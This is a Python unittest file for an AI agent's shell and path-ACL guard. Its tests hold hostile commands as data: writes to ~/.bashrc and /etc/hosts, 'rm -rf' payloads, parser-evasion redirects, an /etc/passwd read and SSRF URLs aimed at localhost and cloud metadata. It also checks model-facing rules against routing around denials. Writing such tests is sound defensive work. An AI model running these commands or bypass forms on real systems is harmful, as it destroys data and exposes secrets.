            (("go", ["build", "."]), ["."]),
            (("pip", ["download", "-d", "/var/lib/x", "pkg"]), ["/var/lib/x"]),
            (("make", ["-C", "/var/lib"]), ["/var/lib"]),
            (("git", ["clone", "https://x", "/var/lib/x"]),
             ["/var/lib/x"]),
            (("git", ["-C", "/var/lib", "checkout", "main"]),
             ["/var/lib"]),
            (("git", ["worktree", "add", "/var/lib/wt", "main"]),
             ["/var/lib/wt"]),
            (("git", ["submodule", "add", "https://x", "/var/lib/sub"]),
             ["/var/lib/sub"]),
        ]
        for (head, args), expected in cases:
            with self.subTest(head=head, args=args):
                self.assertEqual(m._shell_write_targets(head, args), expected)

    def test_outside_targets_are_denied(self):
        for cmd in ("git clone https://x.invalid/r /var/lib/gitclone",
                    "git -C /var/lib/repo checkout main",
                    "git -C /var/lib/repo config user.name x",
                    "git --git-dir /var/lib/repo/.git config user.name x",
                    "git -C /var/lib/repo --git-dir .mygit config user.name x",
                    "git worktree add /var/lib/wt main",
                    "git -C /var/lib/repo tag v1",
                    "git -C /var/lib/repo branch new",
                    "git -C /var/lib/repo remote add origin https://x",
                    "git -C /var/lib/repo stash",
                    "tar -xf a.tar -C /var/lib/tarout",
                    "tar -xP -f a.tar",
                    "tar xPf a.tar",
                    "tar xCf /var/lib/tarout a.tar",
                    "sort -o /var/lib/sorted.txt input",
                    "awk -i inplace '{print}' /var/lib/awkfile",
                    "patch -d /var/lib -p0 -i f.patch",
                    "npm --prefix /var/lib/npm install",
                    "npm -g install pkg",
                    "yarn global add pkg",
                    "unzip a.zip -d /var/lib/unzip",
                    "gzip /var/lib/file",
                    "rsync -a src/ /var/lib/rsync/",
                    "pip install --target /var/lib/pip pkg",
                    "pip download -d /var/lib/pip pkg",
                    "cargo build --target-dir /var/lib/cargo",
                    "go build -o /var/lib/go/bin .",
                    "make -C /var/lib"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)

    def test_project_targets_are_allowed(self):
        for cmd in ("git clone https://x.invalid/r",
                    "git checkout main",
                    "tar -xf a.tar",
                    "tar -cf out.tar .",
                    "tar xf a.tar",
                    "tar cvf out.tar .",
                    "sort -o out.txt input",
                    "awk -i inplace '{print}' f",
                    "patch -p1 -i f.patch",
                    "npm install",
                    "unzip a.zip",
                    "gzip f",
                    "rsync -a src/ dest/",
                    "pip install --target ./vendor pkg",
                    "pip download -d ./dist pkg",
                    "cargo build",
                    "go build -o bin/app .",
                    "go build .",
                    "make",
                    "perl -pi -e 's/x/y/' f"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd), cmd)

    def test_effective_cwd_is_used(self):
        # `/var/lib` exists, so `cd` succeeds and the write is outside.
        self.assertIsNotNone(self._scan("cd /var/lib && npm install"))
        self.assertIsNotNone(self._scan("cd /var/lib && make"))
        self.assertIsNotNone(self._scan("cd /var/lib && go build ."))
        # A nonexistent target makes the `cd` fail, as bash does.
        self.assertIsNone(self._scan("cd /nonexistent-aq-dir && npm install"))

    def test_gate_denies_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        for cmd in ("git clone https://x.invalid/r /var/lib/x",
                    "tar -xf a.tar -C /var/lib/x",
                    "make -C /var/lib"):
            with self.subTest(cmd=cmd):
                res = m.check_shell_approval(cmd, self.ctx)
                self.assertFalse(res["approved"], cmd)
                self.assertEqual(res["effect"], "deny", cmd)

    def test_user_installs_are_graded(self):
        # `pip --user` and `cargo install` land in home dotfiles; `go install`
        # lands in ~/go, covered by the home_tools ask rule. All three must
        # ask (non-TTY denies), not silently allow.
        with patch.object(m.PathAcl, "prompt", return_value=False):
            for cmd in ("pip install --user pkg",
                        "cargo install ripgrep",
                        "go install example.com/cmd@latest"):
                with self.subTest(cmd=cmd):
                    res = self._scan(cmd)
                    self.assertIsNotNone(res, cmd)
                    self.assertFalse(res["approved"], cmd)

    def test_user_install_targets(self):
        home = os.path.realpath(os.path.expanduser("~"))
        for cmd, target in (
                ("pip install --user pkg", os.path.join(home, ".local")),
                ("cargo install ripgrep", os.path.join(home, ".cargo")),
                ("go install example.com/cmd@latest",
                 os.path.join(home, "go", "bin"))):
            with self.subTest(cmd=cmd):
                plan = m._shell_access_plan(cmd)
                self.assertIn((target, "write"),
                              {(e["real"], e["op"]) for e in plan}, cmd)

    def test_user_install_project_forms_stay_allowed(self):
        self.assertIsNone(self._scan(
            "pip install --user --target ./vendor pkg"))
        self.assertIsNone(self._scan("cargo install --list"))
        self.assertIsNone(self._scan("go build -o bin/app ."))
        self.assertIsNone(self._scan("cargo build"))

    def test_home_tool_dir_asks_but_yields_to_cwd(self):
        acl = self.ctx.path_acl
        go = os.path.join(os.path.expanduser("~"), "go")
        self.assertEqual(
            acl.evaluate("write", os.path.realpath(os.path.join(go, "bin", "x")))[0],
            "ask")
        with patch("os.getcwd", return_value=os.path.join(go, "src", "proj")):
            self.assertEqual(
                acl.evaluate(
                    "write",
                    os.path.realpath(os.path.join(go, "src", "proj", "out")))[0],
                "allow")

    def test_read_only_forms_are_not_writes(self):
        for cmd in ("tar -tf out.tar",
                    "sort input",
                    "awk '{print}' f",
                    "npm ls",
                    "unzip -l a.zip",
                    "gzip -c f",
                    "rsync -n -a src/ /var/lib/x/",
                    "make -n",
                    "git status",
                    "git -C /var/lib/repo tag",
                    "git -C /var/lib/repo tag -l",
                    "git -C /var/lib/repo branch -a",
                    "git -C /var/lib/repo remote -v",
                    "git -C /var/lib/repo stash list",
                    "git apply --check f.patch",
                    "perl -MList::Util -e 'print 1' /var/lib/x"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd), cmd)

    def test_access_plan_reports_the_visible_targets(self):
        plan = m._shell_access_plan("sort -o /var/lib/x input")
        self.assertIn(("write", "/var/lib/x"),
                      {(e["op"], e["real"]) for e in plan})
        plan = m._shell_access_plan("cd /var/lib && npm install")
        self.assertIn(("write", "/var/lib"),
                      {(e["op"], e["real"]) for e in plan})


class TestH6CodeLaunchers(unittest.TestCase):
    """H6: host code launchers ask, with a narrow Git read whitelist.

    The permission config allow-lists python/node/java/make/npm/pip/cargo/go/git
    for bwrap (the gate is skipped) and `trusted` (auto-confirm), but a
    non-auto host session must confirm them. Git is `git * -> ask` plus the
    read-only forms that cannot run a hook or write. CWD leniency must not
    turn an ask into an allow (`python3 script.py` looks like a project path).
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _verdict(self, command):
        return m.shell_check_command(
            command, m.DEFAULT_SHELL_PERMISSION, m._SHELL_SESSION_APPROVED)

    def test_launchers_ask(self):
        for cmd in ("python3 script.py", "python -c 'print(1)'",
                    "python3.12 -c 'print(1)'", "node app.js",
                    "nodejs app.js", "java -jar app.jar",
                    "javac -d out Foo.java",
                    "make", "make all", "npm install", "npm ls",
                    "pip install pkg", "pip list", "pip3 install pkg",
                    "cargo build", "cargo metadata", "go build .",
                    "go version"):
            with self.subTest(cmd=cmd):
                self.assertEqual(self._verdict(cmd)["effect"], "ask", cmd)

    def test_git_mutations_ask(self):
        for cmd in ("git commit -m x", "git fetch", "git cherry-pick abc",
                    "git bisect run make", "git tag v1", "git branch new",
                    "git remote add origin x", "git config user.name x",
                    "git checkout main", "git worktree add ../wt",
                    # Removed from the whitelist: they can run repo helpers.
                    "git status", "git log", "git diff HEAD", "git show HEAD",
                    "git grep foo"):
            with self.subTest(cmd=cmd):
                self.assertEqual(self._verdict(cmd)["effect"], "ask", cmd)

    def test_git_external_diff_ask(self):
        """`--ext-diff`/`--textconv` execute repository-supplied helpers."""
        for cmd in ("git diff --ext-diff",
                    "git show --ext-diff HEAD",
                    "git diff --textconv"):
            with self.subTest(cmd=cmd):
                self.assertEqual(self._verdict(cmd)["effect"], "ask", cmd)

    def test_git_reads_are_allowed(self):
        for cmd in ("git ls-files", "git rev-parse HEAD", "git tag -l",
                    "git branch -a", "git remote -v",
                    "git config --get user.name"):
            with self.subTest(cmd=cmd):
                self.assertEqual(self._verdict(cmd)["effect"], "allow", cmd)

    def test_host_non_tty_denies_launchers(self):
        with patch("sys.stdin.isatty", return_value=False):
            for cmd in ("python3 script.py", "make", "npm install",
                        "git commit -m x"):
                with self.subTest(cmd=cmd):
                    res = m.check_shell_approval(cmd, self.ctx)
                    self.assertFalse(res["approved"], cmd)
                    self.assertEqual(res["effect"], "ask", cmd)

    def test_auto_and_bwrap_still_run_them(self):
        self.ctx.auto_confirm = True
        self.assertTrue(m.check_shell_approval("python3 script.py",
                                               self.ctx)["approved"])
        self.assertTrue(m.check_shell_approval("git commit -m x",
                                               self.ctx)["approved"])
        self.ctx.auto_confirm = False
        self.assertTrue(m.check_shell_approval(
            "python3 script.py", self.ctx, executor_mode="bwrap")["approved"])
        self.assertTrue(m.check_shell_approval(
            "make", self.ctx, executor_mode="container")["approved"])


class TestShellExecdirCwd(unittest.TestCase):
    """`find -execdir` does not inherit the cwd (H3 review P1).

    `-exec` runs where `find` runs, but `-execdir`/`-okdir` run in the
    directory of each matched file. With `-L` a symlink can point outside the
    project, so a relative write in the payload escaped the ACL when the outer
    cwd was inherited (`find -L link -execdir sh -c 'echo x > rel' \\;` wrote
    outside). The cwd is statically unknowable, so a relative write there is
    refused (fail-closed) and a destructive payload is hard-denied; an absolute
    path is still graded normally.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_relative_write_is_not_resolved_against_the_project(self):
        for cmd in ("find -L . -execdir sh -c 'echo x > rel' \\;",
                    "find . -execdir tee rel \\;",
                    "find . -execdir sh -c 'cp a b' \\;"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)
                self.assertIn("unresolved cd", res["reason"], cmd)

    def test_gate_denies_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        for cmd in ("find -L . -execdir sh -c 'echo x > rel' \\;",
                    "find . -execdir tee rel \\;"):
            with self.subTest(cmd=cmd):
                res = m.check_shell_approval(cmd, self.ctx)
                self.assertFalse(res["approved"], cmd)
                self.assertEqual(res["effect"], "deny", cmd)

    def test_destructive_payload_is_hard_denied(self):
        for cmd in ("find -L . -execdir sh -c 'rm -rf *' \\;",
                    "find . -execdir rm -f {} \\;",
                    "find . -okdir rm -f {} \\;"):
            with self.subTest(cmd=cmd):
                res = m.check_shell_approval(cmd, self.ctx)
                self.assertFalse(res["approved"], cmd)
                self.assertEqual(res["effect"], "deny", cmd)
                self.assertIn("BLOCKED (rejected)", res.get("message", ""), cmd)

    def test_exec_keeps_the_inherited_cwd(self):
        # Control: `-exec` runs where find runs, so a project write is allowed.
        self.assertIsNone(self._scan("find . -exec sh -c 'echo x > rel' \\;"))

    def test_symlink_to_the_outside_is_denied(self):
        outside = tempfile.mkdtemp()
        link_name = os.path.basename(tempfile.mkdtemp(dir=os.getcwd()))
        os.rmdir(os.path.join(os.getcwd(), link_name))
        link = os.path.join(os.getcwd(), link_name)
        try:
            os.symlink(outside, link)
            # The symlink really points outside the project.
            self.assertEqual(os.path.realpath(link), os.path.realpath(outside))
            cmd = f"find -L {shlex.quote(link_name)} -execdir " \
                  "sh -c 'echo x > rel' \\;"
            self.ctx.auto_confirm = True
            res = m.check_shell_approval(cmd, self.ctx)
            self.assertFalse(res["approved"])
            self.assertIn("unresolved cd", res.get("message", ""))
        finally:
            if os.path.islink(link):
                os.unlink(link)
            os.rmdir(outside)

    def test_access_plan_marks_the_execdir_write_unknown(self):
        plan = m._shell_access_plan("find . -execdir tee rel \\;")
        self.assertIn(("write", None), {(e["op"], e["real"]) for e in plan})
        self.assertNotIn(
            ("write", os.path.realpath(os.path.join(os.getcwd(), "rel"))),
            {(e["op"], e["real"]) for e in plan})


class TestShellLineContinuationInWords(unittest.TestCase):
    """`\\`+newline is deleted before tokenizing, even inside a word (G2).

    `_shell_scan_word` kept the two characters, so the target became
    `\\⏎~/.bashrc`: no leading `~`, `expanduser` a no-op, realpath under the CWD,
    CWD leniency, allow — while bash writes `~/.bashrc`.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_leading_continuation_in_the_target(self):
        res = self._scan("echo hacked > \\\n~/.bashrc")
        self.assertIsNotNone(res)
        self.assertIn(".bashrc", res["reason"])

    def test_continuation_inside_the_word(self):
        self.assertIsNotNone(self._scan("echo hacked > ~/\\\n.bashrc"))

    def test_continuation_inside_double_quotes(self):
        self.assertIsNotNone(self._scan('echo hacked > "~/\\\n.bashrc"'))

    def test_continuation_does_not_split_the_command(self):
        # `echo hi \<NL>rm -rf ~` is one command for bash; the guard must still
        # see the `rm` (fail-closed).
        nodes = m._shell_breakdown("echo hi \\\nrm -rf ~")
        self.assertEqual(len(nodes), 1)
        self.assertIn("rm -rf ~", nodes[0].pattern)

    def test_continuation_joins_a_word_like_bash(self):
        self.assertEqual(m._shell_breakdown("echo a\\\nb")[0].tokens,
                         ["echo", "ab"])

    def test_no_phantom_empty_operand(self):
        self.assertEqual(m._shell_breakdown("echo a \\\n b")[0].tokens,
                         ["echo", "a", "b"])


class TestShellFdRedirectTargets(unittest.TestCase):
    """`>&file` is a file write; `2>&1`/`>&-` are fd operations (G3).

    `>&` was excluded from the write-redirection set on the assumption that its
    target is always an fd number. Bash accepts `>&file` (verified: it writes the
    file), so `echo hacked >&~/.bashrc` was an `allow` whose destination no rule
    inspected.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_file_target_is_collected(self):
        node = m._shell_breakdown("echo hacked >&~/.bashrc")[0]
        self.assertEqual(node.redirect_targets, ["~/.bashrc"])

    def test_file_target_is_gated(self):
        self.assertIsNotNone(self._scan("echo hacked >&~/.bashrc"))
        self.assertIsNotNone(self._scan("echo hacked >&/etc/hosts"))

    def test_fd_forms_stay_silent(self):
        for cmd in ("echo x >&1", "echo x >&-", "echo x 2>&1"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd))
                self.assertEqual(m._shell_breakdown(cmd)[0].redirect_targets, [])
        # A real target *after* an fd duplication is still collected (and still
        # silent, because /dev/null is a discard device).
        self.assertIsNone(self._scan("echo x 2>&1 >/dev/null"))
        self.assertEqual(
            m._shell_breakdown("echo x 2>&1 >/dev/null")[0].redirect_targets,
            ["/dev/null"])

    def test_digit_target_is_not_a_file(self):
        self.assertEqual(m._shell_breakdown("echo x >&1")[0].redirect_targets, [])


class TestShellRedirectWriteSemantics(unittest.TestCase):
    """A redirect target is a write, so the write half of the policy grades it (G4).

    `>> /etc/hosts` used to be scanned with `evaluate("read", …)`: the `/etc` rule
    asks, and `auto_confirm` answers yes. The C2 fix's own promise is "writes
    outside the project stay deny", so the target is graded as a write; an
    operand stays read (the command may read or write it).
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_etc_target_is_a_hard_deny(self):
        for cmd in ("echo x >> /etc/hosts", "echo x > /etc/config",
                    "echo x >&/etc/hosts"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"])
                self.assertIn("denied by path ACL rule", res["reason"], cmd)

    def test_proc_and_sys_targets_are_hard_denies(self):
        for cmd in ("echo x > /proc/self/comm", "echo x > /sys/kernel/x"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIn("denied by path ACL rule", res["reason"])

    def test_auto_confirm_cannot_approve_it(self):
        self.ctx.auto_confirm = True
        res = m.check_shell_approval("echo x >> /etc/hosts", ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_home_dotfile_still_asks(self):
        res = self._scan("echo x > ~/.bashrc")
        self.assertFalse(res["approved"])
        self.assertIn("no TTY to ask", res["reason"])

    def test_cwd_target_is_allowed(self):
        self.assertIsNone(self._scan("echo x > out.txt"))

    def test_outside_relative_target_is_denied(self):
        # Redirect targets use the full write policy, not explicit-only:
        # the default outside-CWD write deny applies.
        res = self._scan("echo x > ../outside.txt")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("denied by path ACL rule", res["reason"])
        gate = m.check_shell_approval("echo x > ../outside.txt", ctx=self.ctx)
        self.assertFalse(gate["approved"])

    def test_cd_redirect_outside_is_denied(self):
        gate = m.check_shell_approval("cd . > ../outside.txt", ctx=self.ctx)
        self.assertFalse(gate["approved"])
        self.assertIn("outside the project", gate.get("message", ""))

    def test_home_escape_redirect_is_denied(self):
        gate = m.check_shell_approval("echo x > ~/../outside.txt", ctx=self.ctx)
        self.assertFalse(gate["approved"])

    def test_tmp_target_keeps_the_scratch_hint(self):
        res = self._scan("echo x > /tmp/out.txt")
        self.assertIn("temporary files", res["reason"])


class TestAclDenialPointsAtTool(unittest.TestCase):
    """A denial is one line: the reason + a pointer to the `path_policy` tool.

    It deliberately does NOT re-send the policy map. The allowed roots are in the
    system prompt, and the full map is one `path_policy` call away, so a repeated
    refusal costs ~200 chars instead of ~700 — and the model still has a defined
    next step (`path_policy`) instead of improvising with `cat`/`python -c`.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _deny(self, op="read", path="/var/lib/aq-probe.log", op_name="read_file"):
        decision, msg = m._path_acl_decision(self.ctx, op, path, tool=op_name, raw_path=path)
        self.assertEqual(decision, "deny")
        return msg

    def test_denial_is_labelled_short_and_points_at_the_tool(self):
        msg = self._deny()
        self.assertTrue(msg.startswith("[path ACL denied]"), msg[:80])
        self.assertIn("outside the project and $HOME, not granted", msg)
        self.assertIn("path_policy", msg)
        self.assertIn("do not bypass", msg)
        self.assertNotIn("path policy for this session:", msg,
                         "the map belongs in path_policy / the prompt, not in every denial")
        self.assertLess(len(msg), 400)

    def test_hard_block_also_points_at_the_tool(self):
        decision, msg = m._path_acl_decision(self.ctx, "read", "/proc/1/mem",
                                             tool="read_file", raw_path="/proc/1/mem")
        self.assertEqual(decision, "deny")
        self.assertIn("System file blocked", msg)
        self.assertIn("path_policy", msg)

    def test_shell_denial_matches(self):
        res = m._shell_acl_scan("python3 -c \"print(open('/etc/passwd').read())\"", self.ctx)
        self.assertIn("[path ACL denied]", res["reason"])
        self.assertIn("path_policy", res["reason"])
        self.assertNotIn("path policy for this session:", res["reason"])
        self.assertLess(len(res["reason"]), 400)

    def test_plan_strict_denial_says_cwd_only(self):
        self.ctx.plan_mode = True
        self.ctx.plan_run = False
        msg = self._deny(path="/etc/passwd")
        self.assertIn("strict plan mode is confined to", msg)
        self.assertIn("path_policy", msg)


class TestPathPolicyTool(unittest.TestCase):
    """`path_policy` is the on-demand map: no filesystem access, no prompt."""

    def setUp(self):
        self.ctx = FakeCtx()
        self.ctx.agentic_mode = True
        self.reg = m.ToolRegistry(ctx=self.ctx)

    def _tool(self, **args):
        return self.reg.execute("path_policy", args)

    def test_map_lists_allowed_ask_denied_and_grants(self):
        self.ctx.path_acl.add("read", "allow", "/tmp", source="session")
        out = self._tool()["output"]
        self.assertIn("path policy for this session:", out)
        self.assertIn(CWD, out)
        self.assertIn("ask", out)
        self.assertIn("/proc/*/mem", out)
        self.assertIn("allow read: /tmp", out)
        self.assertIn("/agentic acl allow", out)

    def test_deny_rules_are_listed_before_grants(self):
        self.ctx.path_acl.add("read", "allow", "/tmp", source="session")
        self.ctx.path_acl.add("read", "deny", "~/.ssh", source="session")
        out = self._tool()["output"]
        self.assertLess(out.index("deny read"), out.index("allow read"))

    def test_map_is_bounded(self):
        for i in range(20):
            self.ctx.path_acl.add("read", "allow", f"/opt/grant{i}", source="session")
        out = self._tool()["output"]
        self.assertIn("more)", out)
        self.assertLess(len(out), 1200)

    def test_cwd_path_reports_allow(self):
        self.assertIn("ALLOW", self._tool(path="./some_file.txt")["output"])

    def test_rule_path_reports_ask_without_prompting(self):
        with patch.object(m.PathAcl, "prompt", side_effect=AssertionError("must not prompt")):
            out = self._tool(path="/etc/passwd")["output"]
        self.assertIn("ASK", out)
        self.assertIn("/etc", out)

    def test_sensitive_virtual_file_reports_hard_deny(self):
        out = self._tool(path="/proc/1/mem")["output"]
        self.assertIn("DENIED", out)
        self.assertIn("hard-blocked", out)

    def test_bad_op_is_an_error(self):
        res = self._tool(path="/tmp/x", op="delete")
        self.assertFalse(res["success"])
        self.assertIn("read", res["error"])

    def test_available_in_strict_plan_mode(self):
        self.ctx.plan_mode = True
        self.ctx.plan_run = False
        self.assertIn("path_policy", m.plan_active_tools(self.ctx))
        self.assertIn("path_policy", self.reg._plan_allowed_tools())

    def test_plan_strict_cwd_allowed_home_read_denied(self):
        self.ctx.plan_mode = True
        self.ctx.plan_run = False
        self.assertIn("ALLOW", self._tool(path="./x.txt")["output"])
        self.assertIn("DENY", self._tool(path="~/notes.txt")["output"])

    def test_implicit_home_read_is_denied_like_the_real_tool(self):
        """P2: a relative escape into $HOME must not be announced as ALLOW.

        `path_policy` used the bare `PathAcl.evaluate` implicit home allowance;
        `_path_acl_decision` additionally requires an explicit home request. A
        model sent to `../etc/passwd` (which resolves under $HOME) was told
        ALLOW and then refused by read_file.
        """
        if CWD == HOME:
            self.skipTest("CWD is $HOME: every home path is also inside the project")
        target = os.path.realpath(os.path.join(HOME, "aq-path-policy-probe.txt"))
        raw = os.path.relpath(target, CWD)
        self.assertFalse(m._raw_is_home_explicit(raw))
        out = self._tool(path=raw, op="read")["output"]
        self.assertIn("DENY", out)
        self.assertIn("not requested explicitly", out)
        decision, msg = m._path_acl_decision(self.ctx, "read", target,
                                             tool="read_file", raw_path=raw)
        self.assertEqual(decision, "deny")
        self.assertIn("not requested explicitly", msg)

    def test_explicit_home_read_is_allowed_like_the_real_tool(self):
        raw = "~/aq-path-policy-probe.txt"
        self.assertIn("ALLOW", self._tool(path=raw, op="read")["output"])
        decision, _ = m._path_acl_decision(
            self.ctx, "read", os.path.realpath(os.path.expanduser(raw)),
            tool="read_file", raw_path=raw)
        self.assertEqual(decision, "allow")

    def test_plan_strict_scratch_dir_is_denied_like_the_real_tool(self):
        """P2: strict plan denies the default-allow scratch dir outside CWD.

        The tool denies every allow outside CWD that is not an explicit session
        read grant; `path_policy` accepted any non-None rule and announced
        ALLOW for the scratch dir.
        """
        self.ctx.plan_mode = True
        self.ctx.plan_run = False
        target = os.path.realpath(os.path.join(m._scratch_root(), "probe.txt"))
        if m._path_is_within(target, CWD):
            self.skipTest("the session scratch dir is inside the project")
        out = self._tool(path=target, op="read")["output"]
        self.assertIn("DENY", out)
        decision, _msg = m._path_acl_decision(self.ctx, "read", target,
                                              tool="read_file", raw_path=target)
        self.assertEqual(decision, "deny")


class TestAgenticPromptPathPolicy(unittest.TestCase):
    """The prompt states the POSITIVE half only; the map lives behind the tool."""

    def setUp(self):
        self.ctx = m.CommandContext()
        self.ctx.backend = 'llamacpp'
        self.ctx.base_url = 'http://127.0.0.1:1'
        self.ctx.model = 'qwen3.5:9b'
        self.ctx.agentic_mode = True
        self.ctx.plan_mode = False
        self.ctx.plan_run = False
        self.loop = m.ChatLoop(self.ctx)
        # CommandContext is a process-wide singleton: restore the ACL rules and
        # the plan flags after each test, or a session grant added here (e.g.
        # `read allow /tmp`) silently changes every later module's expectations.
        rules = list(self.ctx.path_acl.rules)

        def _restore():
            self.ctx.path_acl.rules = list(rules)
            self.ctx.plan_mode = False
            self.ctx.plan_run = False
            self.ctx.agentic_mode = False
        self.addCleanup(_restore)

    def test_agentic_prompt_lists_allowed_paths_only(self):
        self.ctx.path_acl.add("read", "allow", "/tmp", source="session")
        system, _tools, _native = self.loop._agentic_prompt_and_tools()
        self.assertIn("## Path access", system)
        self.assertIn("allowed here:", system)
        self.assertIn(CWD, system)                       # what the model may use
        self.assertIn("granted this session: /tmp", system)
        self.assertIn("path_policy", system)             # where the rest lives
        self.assertNotIn("path policy for this session:", system,
                         "the full ask/denied map belongs to the path_policy tool")

    def test_plan_prompt_restricts_to_cwd(self):
        self.ctx.plan_mode = True
        self.ctx.plan_run = False
        system, _tools, _native = self.loop._agentic_prompt_and_tools()
        self.assertIn("read only — strict plan mode", system)


class TestRulesBlockPathPolicyRule(unittest.TestCase):
    """The shared rules block makes `path_policy` the reflex after a denial.

    The denial line already names the tool; this rule makes it a standing
    instruction for every model and every prompt style (native/inline, normal
    and plan), so the model does not improvise with `cat`/`python -c`.
    """

    def test_rule_present_for_every_prompt_style(self):
        for model in ('qwen3.5:9b', 'nemotron-cascade', 'some-unknown:latest'):
            for plan in (False, True):
                prompt = m.get_agentic_prompt(model, plan_mode=plan)
                self.assertIn("Call path_policy once", prompt, model)
                self.assertIn("do NOT retry it with run_command/run_python", prompt, model)

    def test_dedicated_tools_are_preferred_over_shell_equivalents(self):
        """Tool choice is steered, not forbidden: shell = run, tools = file I/O."""
        for model in ('qwen3.5:9b', 'nemotron-cascade', 'some-unknown:latest'):
            for plan in (False, True):
                prompt = m.get_agentic_prompt(model, plan_mode=plan)
                self.assertIn("instead of shell equivalents", prompt, model)
                self.assertIn("Use run_command (when a shell is available) to RUN things",
                              prompt, model)

    def test_read_file_description_does_not_invite_the_bypass(self):
        """A denial must not point at run_command — that is the ACL bypass."""
        desc = m.AGENTIC_TOOL_DEFS["read_file"]["description"]
        self.assertNotIn("use run_command instead", desc)
        self.assertIn("call path_policy once", desc)
        self.assertIn("do not route around the refusal", desc)

    def test_write_file_description_names_the_scratch_dir_for_temporary_files(self):
        desc = m.AGENTIC_TOOL_DEFS["write_file"]["description"]
        self.assertIn("session scratch dir", desc)
        self.assertIn("wiped at exit", desc)


class TestShellApprovalPrompt(unittest.TestCase):
    """The `a` answer is session-scoped (nothing persisted) and broader than `s`."""

    def setUp(self) -> None:
        m._SHELL_SESSION_APPROVED.clear()

    def tearDown(self) -> None:
        m._SHELL_SESSION_APPROVED.clear()

    def _verdict(self) -> dict:
        verdict = m.shell_check_command("ssh host", m.DEFAULT_SHELL_PERMISSION)
        self.assertEqual(verdict["effect"], "ask")
        self.assertEqual(verdict["patterns"], ["ssh host"])
        self.assertEqual(verdict["always"], ["ssh *"])
        return verdict

    def test_prompt_label_does_not_claim_always(self):
        with patch("builtins.input", return_value="a") as fake_input:
            m._shell_prompt_approval("ssh host", self._verdict())
        prompt = fake_input.call_args[0][0]
        self.assertIn("a=session", prompt)
        self.assertNotIn("a=always", prompt)

    def test_always_answer_adds_exact_and_broader_patterns(self):
        with patch("builtins.input", return_value="a"):
            res = m._shell_prompt_approval("ssh host", self._verdict())
        self.assertTrue(res["approved"])
        added = [rule["pattern"] for rule in m._SHELL_SESSION_APPROVED]
        self.assertIn("ssh host", added)
        self.assertIn("ssh *", added)

    def test_session_answer_adds_only_exact_pattern(self):
        with patch("builtins.input", return_value="s"):
            m._shell_prompt_approval("ssh host", self._verdict())
        added = [rule["pattern"] for rule in m._SHELL_SESSION_APPROVED]
        self.assertEqual(added, ["ssh host"])

    def test_session_approvals_are_deduplicated_and_bounded(self):
        m._remember_shell_approval("git status")
        m._remember_shell_approval("git status")
        self.assertEqual(len(m._SHELL_SESSION_APPROVED), 1)
        for i in range(m.SHELL_SESSION_APPROVED_MAX + 20):
            m._remember_shell_approval(f"cmd-{i} *")
        self.assertLessEqual(len(m._SHELL_SESSION_APPROVED),
                             m.SHELL_SESSION_APPROVED_MAX)


class TestFetchUrlSchemeGuard(unittest.TestCase):
    """fetch_url must not become a local-read primitive (Path ACL bypass)."""

    def test_file_scheme_does_not_read_local_file(self):
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
            f.write("SENTINEL-LOCAL-READ")
            path = f.name
        try:
            text, tool = m.fetch_and_convert_url("file://" + path)
        finally:
            os.unlink(path)
        self.assertEqual(tool, "None")
        self.assertTrue(text.startswith("[Failed to fetch URL:"), text)
        self.assertNotIn("SENTINEL-LOCAL-READ", text)

    def test_rejected_schemes_and_malformed_urls(self):
        for url in ("file:///etc/hostname", "ftp://example.com/x",
                    "data:text/plain,hi", "gopher://example.com/",
                    "/etc/passwd", "http://", "http:/example.com"):
            with self.subTest(url=url):
                text, tool = m.fetch_and_convert_url(url)
                self.assertEqual(tool, "None")
                self.assertTrue(text.startswith("[Failed to fetch URL:"), text)

    def test_curl_fallback_rejects_file_scheme(self):
        self.assertEqual(m._curl_fetch_text("file:///etc/hostname"), ("", False))

    def test_fetch_tool_reports_scheme_rejection(self):
        out = m._tool_handle_fetch_url(None, {"url": "file:///etc/hostname"})
        self.assertFalse(out["success"])
        self.assertIn("only http", out["error"])

    def test_http_and_https_pass_the_guard(self):
        for url in ("http://example.com/x", "HTTPS://example.com/y"):
            with self.subTest(url=url):
                # Allow-list the name so the test needs no DNS (offline box) and
                # still exercises the scheme check + transport.
                with patch.dict(os.environ,
                                {m.FETCH_ALLOW_HOSTS_ENV: "example.com"}), \
                     patch("ollamaquery2._request_with_retry",
                           side_effect=Exception("transport-reached")), \
                     patch("ollamaquery2._curl_fetch_text", return_value=("", False)):
                    text, tool = m.fetch_and_convert_url(url)
                self.assertIn("transport-reached", text)


class TestSSRFGuard(unittest.TestCase):
    """fetch_url only reaches globally routable addresses (SSRF).

    The three layers: URL-level check, a connect that uses the address it
    graded (no second lookup, so DNS rebinding fails), and per-hop re-checks
    for redirects on both transports.
    """

    def test_url_level_blocks_the_classics(self):
        blocked = [
            "http://127.0.0.1/", "http://localhost/", "http://127.1/",
            "http://2130706433/", "http://0x7f.1/", "http://0177.0.0.1/",
            "http://169.254.169.254/", "http://10.0.0.1/",
            "http://100.64.0.1/", "http://192.0.0.1/", "http://0/",
            "http://[::1]/", "http://[::ffff:127.0.0.1]/",
            "http://[::ffff:169.254.169.254]/", "http://[2002:a9fe:a9fe::]/",
